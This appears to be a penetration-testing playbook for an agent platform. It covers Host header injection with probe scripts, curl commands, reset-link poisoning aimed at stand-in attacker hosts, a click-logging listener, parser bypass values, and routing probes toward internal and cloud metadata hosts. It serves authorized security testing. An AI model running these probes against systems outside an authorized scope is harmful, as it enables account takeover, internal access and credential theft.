---
name: host-header-injection
aliases: ["host-header-injection"]
category: vulnerabilities
description: Executable Host header injection procedure - forwarding-header precedence probes, reset and magic-link poisoning, routing SSRF, tenant and admin-gate bypass, cache interaction, SSR fetch base, decision tree, validation, false positives, chain-to-impact, evidence bar and platform handoff.
depends_on: []
---

# Host Header Injection

The Host header, and the forwarding headers a proxy adds beside it, are the application's idea of which
name the client asked for. Any code that turns that idea into a URL, a routing decision, an access
comparison or a cache key is trusting a value the client chose. The task is not to find a strange
header in a response; it is to find the place where the name becomes authority.

The class reduces to three legs, and every test measures one:

1. **A program consumes a request-supplied name.** It builds an absolute URL (reset link, canonical
   tag, `base href`, OAuth redirect, webhook callback), picks a virtual host or upstream, compares a
   host against an allowlist, or keys a cache.
2. **Your header wins that component's precedence contest.** The component may read `Host`, a
   forwarding header, or a duplicate of either; the winner matters, not what you sent.
3. **A consumer acts on the result.** A victim's mail client fetches the poisoned link, a browser
   follows the redirect or loads the base URL, a cache serves your bytes to others, an internal service
   answers because routing changed, or an access check passes.

Remove leg one and you have a header echoed in a body: cosmetic. Remove leg two and the value is
normalized or stripped: record the negative. Remove leg three and nobody reads the value: informational.
A `Location` pointing at your host with no victim is not yet impact; a reset mail whose link points at
your host is.

## Ownership boundary

| Question | Owner |
|---|---|
| CR or LF in a host value, or a second header after the request line | `crlf-injection` |
| Cache key and cache rule divergence after a cacheable endpoint is confirmed | `cache-poisoning` |
| Reset-token state machine: entropy, single use, binding, races, token in response | `password-reset-flow-attacks` |
| Server-side fetch of a URL you choose in full, not a host-derived URL | `ssrf` |
| Virtual-host enumeration as a routing or asset-discovery fact | `recon-vhost-fuzzing` |
| Reaching the origin past a WAF or IP gate with no host-derived effect | `waf-bypass`, `origin-ip-discovery` |
| Tenant isolation as a systematic principal-per-endpoint matrix | `auth-matrix-systematic` |
| An unencoded host value rendered into HTML that executes | `xss` |

- The host value as a CRLF carrier is `crlf-injection`; this file stays with the name being trusted. A
  bare CR after the method that survives a load balancer and changes what the backend parses is
  registered here as a routing fact, but the byte procedure is theirs.
- Cache poisoning is this file's most common impact and `cache-poisoning`'s procedure. Learn the cache
  key and prove one clean read here; the poisoning discipline, busters and TTL bounds are theirs.
- A reset mail with your host in the link is this class. A predictable, leaked or reused token is
  `password-reset-flow-attacks`; when both are present, the host-derived delivery is the primitive.
- `ssrf` owns the fetcher. This file owns the case where the fetcher's base URL or routing came from
  the request name.

## Mechanism table

| Mechanism | The assumption that breaks | What you can see | First test |
|---|---|---|---|
| Absolute URL from Host | Infrastructure names are trusted | Your marker in `Location`, `href`, `action`, `src`, JSON link | Test 1 |
| Forwarded host over plain Host | A proxy header cannot reach the origin unless the proxy sets it | Marker from `X-Forwarded-*` while `Host` stays clean | Test 2 |
| Duplicate Host | There is one Host field per request | Proxy and backend disagree: one validates, the other routes | Test 3 |
| Absolute-form request line | The request target is a path | `GET http(s)://your-host/` accepted while `Host` stays valid | Test 3 |
| Host into the reset link | The mail template uses configuration, not the request | Reset mail whose link host is yours | Test 4 |
| Host into URL parsing | Host is a hostname, so parsing cannot change the authority | A built URL whose authority is yours with the target in userinfo or path | Test 5 |
| Host into routing | The vhost map is internal, so internal names are unreachable | An internal page, an admin UI, a metadata answer | Test 6 |
| Host outside the cache key | The cache stores one body per URL | Stored body with your marker read from a clean client | Test 7 |
| Host into an access comparison | The gate is on the origin, not the name | Admin route, tenant data or preview feature opens for a name you sent | Test 8 |
| Host into a server-side fetch base | SSR renders what the browser sees, not a URL it invents | Server-side request to your host in a listener log | Test 9 |

Every row is decided by a probe. Version matrices explain a failed probe and choose the next variant;
they never write off a host, because vendors backport and hand-rolled handlers ignore framework policy.

## Discovery signals

| Signal | Where to find it | Why it is worth a probe |
|---|---|---|
| Absolute URLs in the body | `canonical`, `og:url`, `base href`, `action=`, sitemap XML | Built at render time from the request name |
| Redirect parameter | `next`, `returnTo`, `redirect_uri`, post-login handlers | Target host may be derived from the request |
| Reset, verify, invite, magic-link endpoints | `/password/reset`, `/account/verify`, `/invite` | Each one mails an absolute link |
| "View in browser" and unsubscribe links | Marketing and notification mails | Templated from the request |
| Webhook and callback registration | Integrations, OAuth apps, CI hooks | Callback URL often built from the current host |
| Host-based admin gate | `admin.`, `internal.`, `staff.`, `preview.` vhosts | Gate compares a name the client can set |
| Multi-tenant routing | `tenant.`, custom domains, wildcard DNS | Routing key is the name you sent |
| Cache headers on any of the above | `X-Cache`, `Age`, `CF-Cache-Status`, `Via` | A cached name reflection is a shared-key bug |
| SSR stack fingerprints | `__NEXT_DATA__`, Angular Universal, Nuxt, SvelteKit | Framework base URL may come from Host |
| Forwarding headers in captured traffic | Proxy history, HAR, app logs in responses | The origin already trusts one of them |

## Attack surface

**Name consumers.** Absolute URL generation for mail and HTML; routing and virtual-host resolution;
upstream selection in a reverse proxy; host allowlists (`ALLOWED_HOSTS`); CORS origin derivation; CSRF
referer comparison; cache keys; short-link generation; webhook and OAuth callback construction;
multi-tenant resolution; access decisions on internal feature hosts.

**Headers a component may read.** `Host`; `X-Forwarded-Host`; `X-Forwarded-For` (host context in logs
and geo features); `X-Forwarded-Proto`; `X-Forwarded-Port`; `X-Original-Host`; `Forwarded` (RFC 7239
`host=`, `proto=`, `for=`, `by=`); `X-Host`; `X-HTTP-Host-Override`; `X-Forwarded-Server`;
`X-Original-URL` and `X-Rewrite-URL` where a framework honours them.

**Where it lives.** Frameworks (Django, Rails, Laravel, Express, Spring, ASP.NET, raw PHP); proxies
(nginx, Apache, HAProxy, Traefik, Envoy); CDNs (Cloudflare, Fastly, Akamai, CloudFront); app servers
(Gunicorn, Puma, Tomcat, IIS); SSR runtimes (Next.js, Angular Universal, Nuxt, SvelteKit); link
shorteners and mail senders. High-value targets: reset and magic-link flows, verification, OAuth
redirect handlers, host-gated admin panels, multi-tenant routing, absolute-URL pages, webhook and
callback registration, invite and share generators.

## Probe harness

One tool, one output format: the raw response head plus a marker scan of the body. Never judge on a
rendered page.

```python
# /tmp/hhi/probe.py <host> <tls 0|1> <variant> [value]: raw response head plus marker lines.
import socket, ssl, sys

HOST    = sys.argv[1]
TLS     = sys.argv[2] == "1"
VARIANT = sys.argv[3]
VALUE   = sys.argv[4] if len(sys.argv) > 4 else "obs-hhi.attacker.test"
PORT    = 443 if TLS else 80

def build(v):
    if v == "plain":     return "GET / HTTP/1.1\r\nHost: %s\r\n" % HOST
    if v == "host":      return "GET / HTTP/1.1\r\nHost: %s\r\n" % VALUE
    if v == "xfh":       return "GET / HTTP/1.1\r\nHost: %s\r\nX-Forwarded-Host: %s\r\n" % (HOST, VALUE)
    if v == "xhost":     return "GET / HTTP/1.1\r\nHost: %s\r\nX-Host: %s\r\n" % (HOST, VALUE)
    if v == "forwarded": return "GET / HTTP/1.1\r\nHost: %s\r\nForwarded: host=%s\r\n" % (HOST, VALUE)
    if v == "dup":       return "GET / HTTP/1.1\r\nHost: %s\r\nHost: %s\r\n" % (HOST, VALUE)
    if v == "dupfh":     return "GET / HTTP/1.1\r\nHost: %s\r\nX-Forwarded-Host: %s\r\nHost: %s\r\n" % (HOST, VALUE, HOST)
    if v == "absolute":  return "GET https://%s/ HTTP/1.1\r\nHost: %s\r\n" % (VALUE, HOST)
    raise SystemExit("unknown variant " + v)

req = (build(VARIANT) + "User-Agent: hhi-probe\r\nAccept: */*\r\nConnection: close\r\n\r\n").encode()
s = socket.create_connection((HOST, PORT), timeout=10)
if TLS:
    s = ssl.create_default_context().wrap_socket(s, server_hostname=HOST)
s.sendall(req)
data = b""
while True:
    chunk = s.recv(65536)
    if not chunk or len(data) > 200000:
        break
    data += chunk
s.close()
head, _, body = data.partition(b"\r\n\r\n")
print(head.decode("latin-1"))
print("--- body lines containing %s ---" % VALUE)
for line in body.decode("latin-1", "replace").splitlines():
    if VALUE in line:
        print(line.strip()[:300])
```

```bash
# The same probes with curl. -D - prints raw headers; -o /dev/null drops the body when you only care.
curl -k -sS -D - -o /tmp/hhi/body.html "https://target.example/" | head -25
curl -k -sS -D - -o /dev/null -H 'Host: obs-hhi.attacker.test' "https://target.example/"
curl -k -sS -D - -o /dev/null -H 'X-Forwarded-Host: obs-hhi.attacker.test' "https://target.example/"
curl -k -sS -D - -o /dev/null -H 'Forwarded: host=obs-hhi.attacker.test' "https://target.example/"
grep -o 'obs-hhi.attacker.test[^"]*' /tmp/hhi/body.html | sort -u
```

Use a fresh marker per probe (`obs-hhi-<n>.attacker.test`) so a cache hit cannot be confused with your
own earlier request. Keep the marker host unregistered until a proof needs a listener: you want to see
it, not serve it.

## Test 1: Baseline and sink classification

Establish what the application does with a name before testing tricks. Run `plain` and `host`, then
classify where the marker lands.

```bash
python3 /tmp/hhi/probe.py target.example 1 plain > /tmp/hhi/base.txt
python3 /tmp/hhi/probe.py target.example 1 host obs-hhi-1.attacker.test
curl -k -sS -H 'Host: obs-hhi-1.attacker.test' "https://target.example/" \
  | grep -Eo '(href|src|action|content)="[^"]*obs-hhi-1[^"]*"' | sort -u
```

| Observation | Reading | Next |
|---|---|---|
| 400 or 421 with a validation message | Host is allowlisted at the edge | Test 2, Test 3 for a bypass |
| 301/302 to your marker host | Redirect built from the request | Test 5 to make it victim-visible |
| Marker in `Location`, `href`, `action`, canonical, `og:url` | URL generator trusts the name | Test 4 if mailed, Test 7 if cached |
| Marker only in a JSON debug field | Internal echo, no consumer yet | Look for the templated artifact |
| 200 with the normal body | Name may be used only for mail or server-side fetches | Test 4, Test 6, Test 9 |
| Same status and body, no marker | Name not consumed on this route | Try other routes before concluding |

## Test 2: Forwarding-header precedence ladder

Send one candidate header at a time against the same route, then send pairs. The winner is the one
whose value appears; the loser shows which layer normalizes.

```bash
python3 /tmp/hhi/probe.py target.example 1 xfh obs-hhi-2a.attacker.test
python3 /tmp/hhi/probe.py target.example 1 xhost obs-hhi-2b.attacker.test
python3 /tmp/hhi/probe.py target.example 1 forwarded obs-hhi-2c.attacker.test

for h in X-Forwarded-Host X-Host X-Original-Host X-HTTP-Host-Override \
         X-Forwarded-Server X-Forwarded-Port X-Forwarded-Proto; do
  code=$(curl -k -sS -o /tmp/hhi/t.txt -w '%{http_code}' \
    -H "$h: obs-hhi-2.attacker.test" "https://target.example/")
  hits=$(grep -c 'obs-hhi-2.attacker.test' /tmp/hhi/t.txt || true)
  echo "$h status=$code marker_lines=$hits"
done
```

Pair tests answer who wins when both are present. `Host: target` plus `X-Forwarded-Host: yours`
reflecting yours means the framework trusts the proxy header; `Host: yours` plus
`X-Forwarded-Host: target` reflecting target means `Host` wins and the forwarded header is inert.| Winner | What it means for the exploit |
|---|---|
| `X-Forwarded-Host` | Send it against the real name: routing stays correct while the URL host changes |
| `Host` | No proxy-header trust; go to duplicate or absolute-form variants |
| `X-Original-Host` or `X-Host` | One specific proxy fronts the app and rewrites the name |
| `Forwarded: host=` | RFC 7239 parsing; try `host="your:port"` quoting variants |
| Neither | The generator uses configuration; move to another route or product |

## Test 3: Wire-level variants

curl cannot reliably send two `Host` fields and cannot make the request target absolute-form, so use
the raw probe.

```python
# Duplicate Host: the front end may validate the first, the backend route on the last.
python3 /tmp/hhi/probe.py target.example 1 dup obs-hhi-3a.attacker.test
# Duplicate around a forwarded header: shows which copy a component keys on.
python3 /tmp/hhi/probe.py target.example 1 dupfh obs-hhi-3b.attacker.test
# Absolute-form target: some servers honour the request-line URL over Host.
python3 /tmp/hhi/probe.py target.example 1 absolute obs-hhi-3c.attacker.test
```

A proxy that validates only the first request on a connection passes the second through unchecked.

```python
# /tmp/hhi/keepalive.py <host>: first request canonical, second poisoned, same connection.
import socket, ssl, sys
HOST = sys.argv[1] or "target.example"
s = socket.create_connection((HOST, 443), timeout=10)
s = ssl.create_default_context().wrap_socket(s, server_hostname=HOST)
one = ("GET / HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n\r\n" % HOST).encode()
two = ("GET / HTTP/1.1\r\nHost: obs-hhi-3d.attacker.test\r\nConnection: close\r\n\r\n").encode()
s.sendall(one); s.recv(65536); s.sendall(two)
out = b""
while True:
    chunk = s.recv(65536)
    if not chunk:
        break
    out += chunk
print(out.decode("latin-1", "replace")[:4000])
```

Duplicate-Host outcomes: some servers use the first value, some the last, some reject, and a reverse
proxy may forward differently from how the application reads. Test both orders. Malformed authorities
(userinfo, port plus userinfo, slash, whitespace, trailing dot, kept port, over-long label) are covered
in Test 5.

## Test 4: Reset, magic-link and invitation poisoning

The strongest version of this class is a mail whose link host is yours. Prove it with two accounts: a
victim-side account you control, and a listener you own.

```bash
# 1. Control: canonical Host. This mail must point at the target.
curl -k -sS -o /dev/null -w '%{http_code}\n' -X POST "https://target.example/password/reset" \
  -H 'Content-Type: application/json' -d '{"email":"victim@your-mail.example"}'

# 2. Poisoned: same request with a forwarded host.
curl -k -sS -o /dev/null -w '%{http_code}\n' -X POST "https://target.example/password/reset" \
  -H 'Content-Type: application/json' \
  -H 'X-Forwarded-Host: obs-hhi-4.attacker.test' \
  -d '{"email":"victim@your-mail.example"}'
```

Read both mails, extract every absolute link, compare the hosts. On the platform the mailbox is
`obsidra_test_account` `action="email_check"` with `subject_contains` and `link_regex`: it returns the
links without exposing unrelated mail. Locally, poll IMAP or a mail catcher and grep `https?://` hosts.

```python
# /tmp/hhi/trap.py <port>: proves a client followed your poisoned link.
import sys
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        open("/tmp/hhi/trap.log", "a").write("%s %s\n" % (self.client_address[0], self.path))
        self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def log_message(self, *a): pass
HTTPServer(("0.0.0.0", int(sys.argv[1])), H).serve_forever()
```

Proof states, weakest to strongest: the mail body contains your host in the link (poisoning exists);
the token in it is valid for the victim account (impact gate); you can complete the reset with it
(account takeover). Report the state you reached, not the one you infer. The same sequence covers
verification links, invitations, "view in browser", unsubscribe links and magic login; teams fix the
reset template and forget the invite template.

## Test 5: URL-generation parsing tricks

When a plain name is rejected but a URL is built, the builder's parser may be the way in. Each row is a
claim that the target appears in a trusted position while the effective authority is yours.

| Host value sent | URL the builder produces | Why it works |
|---|---|---|
| `obs-hhi-5.attacker.test` | `https://obs-hhi-5.attacker.test/reset?token=T` | Direct trust |
| `target.example:@obs-hhi-5.attacker.test` | `https://target.example:@obs-hhi-5.attacker.test/reset` | Userinfo; target is the username, yours the host |
| `target.example:443@obs-hhi-5.attacker.test` | same shape with a port | Older parsers accept port before `@` |
| `obs-hhi-5.attacker.test/target.example` | `https://obs-hhi-5.attacker.test/target.example/reset` | Slash ends the authority at your name |
| `obs-hhi-5.attacker.test?x=target.example` | `https://obs-hhi-5.attacker.test?x=target.example` | Query closes the host |
| `obs-hhi-5.attacker.test#@target.example` | `https://obs-hhi-5.attacker.test#@target.example` | Fragment boundary |
| `obs-hhi-5.attacker.test\@target.example` | browser-dependent | Backslash treated as slash by some parsers |
| `//obs-hhi-5.attacker.test` | `https://obs-hhi-5.attacker.test/` | Scheme-relative authority override when joined |
| `%2F%2Fobs-hhi-5.attacker.test` | decoded after the allowlist check | Double decoding |
| `obs-hhi-5.attacker.test.` | DNS-equal to yours, string-different from target | Trailing-dot normalization |

Whitespace splits (`Host: target\<TAB>yours`) and port-kept names belong to the same family: one
component strips, the next uses the remainder. Send them through `probe.py` with `%09` and `:443`.

```bash
for v in 'target.example:@obs-hhi-5.attacker.test' \
         'obs-hhi-5.attacker.test/target.example' \
         '//obs-hhi-5.attacker.test'; do
  curl -k -sS -o /tmp/hhi/v.txt -H "Host: $v" "https://target.example/"
  echo "== $v"; grep -Eo 'https?://[^"<> ]+' /tmp/hhi/v.txt | sort -u | head -5
done
```

Judge with the parser the victim uses, not your shell: open the built URL in `browser_session` and read
the address bar and the network target. A URL only curl parses as yours is not a finding.

## Test 6: Routing SSRF and virtual-host reachability

If the proxy routes on the name, the name selects the backend: an internal virtual host reachable
through a public listener, or a proxy that builds an upstream from the name.

```bash
# A public address asked for an internal name.
curl -k -sS -D - -o /tmp/hhi/internal.html -H 'Host: internal-admin.target.local' \
  "https://203.0.113.10/"
grep -Ei 'title|admin|dashboard' /tmp/hhi/internal.html | head

for h in localhost 127.0.0.1 internal-admin.target.local kubernetes.default.svc \
         metadata.google.internal 169.254.169.254; do
  printf '%-32s ' "$h"
  curl -k -sS -o /dev/null -w '%{http_code} %{size_download}\n' --max-time 8 \
    -H "Host: $h" "https://target.example/"
done
```

Signature: status, length or body class changes with the name while the request still goes to the
public address. An internal console served through a public ingress is a routing finding; a metadata
body is `ssrf` impact and follows that file's proof bar. Blind variant: point the name at an OAST host
and see whether the server itself connects; a callback from the target's egress proves the server used
your name, a callback from your own address proves nothing.

The nginx shape `proxy_pass http://$host;` is the clearest example: the name becomes the upstream.
Other pairs: port-kept names that reach a closed port (timing), names with a path that escapes a
prefix, and `@`-prefixed targets that confuse an upstream URL parser. A TLS front end that routes by
SNI but passes `Host` to the app desyncs routing from application logic; test the pair by sending
SNI-correct but Host-different names. The rebinding variant resolves the name to an allowed address at
validation time and to an internal one later; without a rebinding proof it is a lead, not a finding.

## Test 7: Cache interaction (one clean read, then hand off)

A name reflection on a cacheable route is a shared-key bug only if the name is outside the key. Learn
the key here in three requests, then let `cache-poisoning` run the procedure.

```bash
# 1. One unique key per probe: a buster the cache has never seen.
curl -k -sS -D /tmp/hhi/h1.txt -o /dev/null -H 'Host: obs-hhi-7.attacker.test' \
  "https://target.example/static/app.js?cb=7a1"
# 2. Cache facts.
grep -Ei 'x-cache|cf-cache-status|age|via|x-served-by|vary' /tmp/hhi/h1.txt
# 3. Clean read of the same URL without the header.
curl -k -sS "https://target.example/static/app.js?cb=7a1" | grep -o 'obs-hhi-7.attacker.test' | head -1
```

| Observation | Reading |
|---|---|
| `X-Cache: HIT` on the clean read, marker present | Name is unkeyed; poisoning candidate |
| `Vary: Host` or a per-host key | Name is keyed; not this class |
| Marker on the clean read, no cache headers | Dynamic page; look for a second consumer |
| Different body per name under distinct keys | Self-poisoning only; informational |

A cache that keys on Host but stores a response whose script base was built from a forwarded header is
the classic combination: the key looks safe while the stored bytes point at you. Stop rules: never
poison a shared key without a bounded TTL check, never run a CPDoS sweep from this file, and confirm the
asset is cacheable before any poisoning.

## Test 8: Access-control comparison and tenant isolation

A host gate is code like `if request.host == "admin.internal": allow`. If the gate compares a header you
can send, it is a bypass.

```bash
# Host-based admin gate: the route exists on the public name but is gated by the internal one.
curl -k -sS -o /tmp/hhi/a1.txt -w 'public %{http_code}\n' "https://target.example/admin"
curl -k -sS -o /tmp/hhi/a2.txt -w 'gated  %{http_code}\n' -H 'Host: admin.internal.target.local' \
  "https://target.example/admin"
wc -c /tmp/hhi/a1.txt /tmp/hhi/a2.txt

# Tenant swap: authenticate as tenant A, ask for tenant B's name with A's identity.
curl -k -sS -H "Authorization: Bearer $TENANT_A_TOKEN" -H 'Host: tenant-b.target.example' \
  "https://target.example/api/users" | head -c 400
```

Proof requirement: the second request returns another principal's data, or performs an action the
public name refuses. A different page title is not impact. On the platform the second identity comes
from `obsidra_test_account` (plan, register, lease) and the full matrix belongs to
`auth-matrix-systematic`.

## Test 9: SSR and server-side fetch base URL

Server-side rendering builds absolute URLs for its own fetches from the request. When the name is
trusted, a page render can make the server fetch from your host.

```bash
curl -k -sS -H 'Host: obs-hhi-9.attacker.test' "https://target.example/" \
  | grep -oE '(src|href)="https?://obs-hhi-9[^"]*"' | head -5
for p in / /_next/data/build-id/index.json /api/config; do
  curl -k -sS -o /dev/null -w "$p %{http_code} %{size_download}\n" \
    -H 'Host: obs-hhi-9.attacker.test' "https://target.example$p"
done
```

Watch your listener. A request from the target's egress means the SSR runtime used your name as a
fetch base; payloads and internal targets then follow `ssrf` Test 3 and Test 5. Angular Universal
`useAbsoluteUrl`, Next.js image and data routes, Nuxt server routes and SvelteKit `load` fetches are
the recurring shapes.

## Framework URL-generation matrix

| Framework | Where the name enters | Bypass when validated | Impact |
|---|---|---|---|
| Django | `request.get_host()` via `build_absolute_uri()` | `X-Forwarded-Host` when `USE_X_FORWARDED_HOST=True` | Reset link points at your host |
| Rails | `request.host` via `_url` helpers | `X-Forwarded-Host` behind a proxy; slash in Host | Reset link, SSRF in outbound calls |
| Laravel | `$request->getHost()` from Symfony HttpFoundation | `X-Forwarded-Host` with trusted proxies; `Forwarded: host=` | Reset and verification mails |
| Express/Node | `req.headers.host` or `req.hostname` | `X-Forwarded-Host` when `trust proxy` is on; duplicate Host | Reset link, OAuth callback |
| Spring Boot | `request.getServerName()` from Host | `X-Forwarded-Host` via `ForwardedHeaderFilter` | Mail links, redirect URLs |
| PHP raw | `$_SERVER['HTTP_HOST']` | No validation to bypass unless the app checks | Any URL built from the request |
| ASP.NET | `Request.Host` | `X-Original-Host`, `X-Forwarded-Host` behind IIS ARR or Front Door | Mail and redirect links |
| Angular Universal | Host via `useAbsoluteUrl` for server fetches | Framework always trusts Host here | SSR-driven SSRF |

## Header precedence matrix

| Server or proxy | What it uses | How to get your value in |
|---|---|---|
| nginx `$host` | Host, lowercased, port dropped, else `server_name` | `X-Forwarded-Host` if the config proxies it; duplicate Host on some versions |
| nginx `$http_host` | Raw Host including port | Port-kept names and authority shapes |
| Apache, `UseCanonicalName Off` | Host to `SERVER_NAME`; first vhost on mismatch | Arbitrary Host accepted; probe the first vhost |
| HAProxy | Host for routing; passes client `X-Forwarded-Host` unless stripped | Inject the forwarded header directly |
| Cloudflare | Validates Host against configured origins | Forwarded header to an origin that trusts it |
| Fastly / Varnish | Host in the key; forwarded header passed when VCL sets it | Unkeyed forwarded header reflected by the origin |
| AWS ALB / CloudFront | Host forwarded; forwarded host not added by default | Origin trusting a header the ALB did not strip |
| GCP classic LB | Host forwarded; bare CR after the method not rejected | Routing fact here; bytes are `crlf-injection` |

## Encoding and normalization variants

Plain name; uppercase and mixed case; trailing dot; trailing port; IDN and Unicode lookalikes;
percent-encoded separators (`%2F`, `%40`, `%2E`); double-encoded separators in a redirect parameter
(`%252%0D` decoding across two layers to slip a path-prefix check); a fragment or query inside the
name; a name with a null; an over-long label; a subdomain of the target where wildcard vhosts exist;
`localhost`, `127.0.0.1`, `[::1]`, decimal and octal IP forms; and the same set again inside every
forwarded header that reflected. When the plain form is rejected, the rejection tells you which
validator runs; the next variant targets that validator.

## Decision tree

```
Start: a request-supplied name reaches a program that builds a URL, routes, keys a cache or gates.
|
+- Any response differ when Host changes (status, length, redirect, body link)?
|   +- No -> name not consumed here. Try mail flows, OAuth, share links, SSR assets, admin and
|   |        tenant vhosts. Record the route as negative, not the host.
|   +- Yes -> which observable?
|       +- Marker in a link, Location, canonical, base href, action, src
|       |   +- Mailed or rendered to a second party?
|       |       +- Mailed -> Test 4: mail, link and token validity are the proof.
|       |       +- Rendered and cacheable -> Test 7 key check, then hand off to cache-poisoning.
|       |       +- Rendered, not cached -> impact only if a victim acts differently; else record.
|       +- Redirect to your name -> Test 5 shapes. Impact when it carries a secret (token, code)
|       |   or a trust claim (branded domain).
|       +- Different backend or internal page -> Test 6. Name the internal service; metadata is
|           ssrf impact and follows that file's bar.
|
+- Host rejected (400/421)? -> Test 2, Test 3, Test 5. One success re-enters the branch above.
|
+- Nothing reflects but the app fetches server-side -> Test 9 listener. A server callback proves the
|  fetch base; internal targets then follow ssrf.
|
+- Access gate compares the name -> Test 8. Need the other principal's data or the privileged action.
|
+- Cache headers present anywhere -> Test 7. Keyed means stop; unkeyed means one clean read, then
   cache-poisoning owns the procedure.
```

## Validation

1. The forged-name request and a baseline request are recorded, with the exact header set and the
   response head.
2. The poisoned artifact exists: a mail with your host in the link, a cached body read from a clean
   client, an internal page whose title names the internal service, or another principal's data.
3. A control request without the forged header does not produce the artifact.
4. The consumer acted, or can be shown to act: the token arrived, the browser resolved your host, the
   cache served the stored bytes, the internal service answered.
5. The name that won is identified (Host, which forwarded header, which duplicate), because the fix
   lands there and a report without it is not actionable.
6. Re-run in a clean session and, for cache claims, a fresh buster, so your own request cannot be the
   stored copy.

## False positives

- The app hardcodes its domain for URL generation and ignores the name: no reflection, no finding.
- A reverse proxy normalizes or allowlists the name before forwarding: the origin never sees yours.
- `ALLOWED_HOSTS` or an equivalent rejects unknown names and the rejection is honest.
- A CDN validates Host against configured origins and never forwards your value.
- The webserver has an explicit `ServerName` or `server_name` and routes there regardless.
- Your marker appears only because a debug page echoes every header; find the templated artifact.
- You are reading your own cache entry: use a unique buster and a second client.
- A redirect to your name with no secret and no victim is an open-redirect candidate, not host-header
  impact; the class boundary is who acts on it.
- DNS rebinding claims without a rebinding proof are theory; a name that resolves differently later is
  not a finding until a connection reaches the internal address.

## Chain to impact

| Chain | What it needs | Impact |
|---|---|---|
| Reset poisoning then token theft | Mail templated from the name, victim clicks, token valid | Full account takeover |
| Magic-link or invite poisoning | Same, against verification or invitation templates | Takeover of the invited identity |
| Unkeyed name then cache poisoning | Cacheable route, name outside the key, second visitor | Stored script or off-site base URL for all visitors |
| Host into SSR fetch base then metadata | SSR fetch from the name, redirect to 169.254.169.254 | Cloud credential theft |
| Routing to internal vhost | A proxy routing by name, an internal listener | Admin panels, metrics, internal APIs |
| Host gate bypass | A gate comparing the name, a route behind it | Privileged features without the internal name |
| Tenant swap | Routing key from the name, identity from tenant A | Cross-tenant data access |
| Branded short link | A short-domain generator building from the name | Trusted-domain phishing |
| Bare CR survives the edge then negative caching | Load balancer forwards the byte, cache stores 501 | Persistent denial of service for one URL |

### Case anchors

Named cases: a Rails `_url` helper trusting Host turned GitLab's Jira OAuth flow
into blind SSRF; a port appended to Host poisoned Shopify's theme CDN cache; a smuggled request
carrying `X-Forwarded-Host` poisoned Basecamp's edge cache; a non-resolving internal subdomain reached
through the public ingress exposed Urban Company internals; an OAuth callback built from Host gave
Periscope TV account takeover; an absolute URL in the request line overrode Host on Apache and nginx;
a bare CR after the method poisoned Google Cloud CDN's negative cache; Angular Universal's
`useAbsoluteUrl` turned Host into SSR SSRF; and a short-domain generator handed Rockstar Games'
trusted domain an attacker destination.

## Evidence bar

| Claim | Minimum evidence | Reject when |
|---|---|---|
| Name is consumed | Baseline plus forged request, response heads shown, marker located | Marker only in a header echoing everything |
| Mail poisoning | The mailed link with your host, and the control mail pointing at the target | A 200 with no mail read |
| Token theft | The token from the poisoned link is valid for the victim account | Link exists but the token is expired or bound elsewhere |
| Cache poisoning | Poison request, clean fetch of the same key, cache status quoted, bounded TTL | Clean fetch without the marker, or only your buster |
| Routing SSRF | Internal service identity (title, banner, version) through the public address | Status or size differs with no identified service |
| Access bypass | The privileged action or another principal's data, with the winning header | A different page title, or a 200 on a route that always 200s |
| Tenant isolation | Tenant B's data returned to tenant A's identity | Only a UI label changed |
| SSR fetch | Server-side callback from the target's egress with your marker | Your own browser made the request |

## Platform execution path

1. `chain-building` with `vulnclass="host-header-injection"` for the chain skeleton and proof bar;
   pass `text` when the class name does not resolve.
2. `program_intel` with `action="scope"`, `platform` and `handle` to confirm host and class are in
   scope; `action="detail"` when host or header issues are capped.
3. `traffic_search` with `host` and `contains` (`reset`, `verify`, `invite`, `redirect`, `login`) or
   `body_contains` for a captured mail or redirect; `traffic_get` with `id`; `traffic_blob` with `hash`
   when truncated. Search before sending anything new: the proxy already holds the canonical requests.
4. `obsidra_test_account` `action="plan"` with `host` or `signup_url` (no requests), then
   `action="register"` with `max_accounts=2` for a victim-side and attacker-side account;
   `action="lease"` with `owner` and `slots` to pin them; secrets stay hidden unless `reveal=true`.
   After the reset request, `action="email_check"` with `subject_contains` or `link_regex` reads the
   link, `otp_regex` covers code flows, `action="delete"` at the end.
5. `browser_session` `action="open"` for a clean profile, `action="navigate"` to the built URL,
   `action="checkpoint"` and `action="screenshot"` for the address bar and console, `action="har"` when
   edge versus origin provenance matters, `action="close"` at the end.
6. `oob_create` only when the proof is blind: read `configured`, embed `url` or the token host, then
   `oob_hits` with `token`, `after_id` and `wait_seconds`; quote `remote_addr`, `user_agent` and path.
7. `record_fact` once per host and sink: `summary` the classification, `detail` the winning header,
   artifact and consumer, `evidence` one line, `confidence` `observed` or `inferred`; negatives only as
   `observed` when the probe was exhaustive.
8. `report_finding` with `vulnclass="host-header-injection"`, `name` within 96 characters (class plus
   endpoint), `severity`, `summary`, `evidence` (mail link, clean cache read, internal page),
   `description` root cause naming the header and the URL builder, `impact` whose account or which
   internal service, `remediation` (build URLs from configured values, reject unknown names),
   `asset_ids`, `intent_id`, `traffic_refs` roles `baseline`/`proof`/`verification`.
9. `bind_finding_traffic` with the standalone `finding_id` and verified refs; then `get_finding_traffic`
   and `update_finding_report` with the `evidence_version` you read. `list_findings` first: host-header
   findings cluster per host. `honeypot_check` before a bulk sweep; `prove_goal` or `goal_met` only
   when a second party's data or session is affected.

## Corpus basis

| Id | What it establishes here |
|---|---|
| `vendor-021` | The same backend is reachable through another rule, listener or origin, and an alternate host name is one of those edges. Why Test 6 enumerates names instead of trusting the protected route. |
| `vendor-003` | Open reverse-proxy detection by sending a unique name as Host and watching for a callback. The blind probe in Test 6. |
| `vendor-001` | Cache key and rule are computed by a different URL parser than the origin's router. Why Test 7 learns the key before any poisoning. |
| `vendor-025` | A path starting with `//` replaces the base authority when a library joins URLs. The scheme-relative row in Test 5. |
| `synack-019` | Reset and recovery takeover mechanisms, including a mail body rendering attacker content beside the link. Basis of Test 4's proof states. |
| `vendor-013` | An access check reading a shadow copy while the source of truth differs; duplicate Host is two representations of one fact. Basis of Test 3. |
| `vendor-005` | Channel-first test design: enumerate every observable before declaring a host unexploitable. Basis of the Test 1 table. |
| `vendor-004` | Parser ambiguity dominates, and a class judged unexploitable without a test was wrong. Why the version matrix never replaces a probe. |

## Pro tips

1. Password reset poisoning is the most common and highest-impact form; start there, then every other
   mail template.
2. Test `Host` and every forwarded header together and separately. Most applications check one.
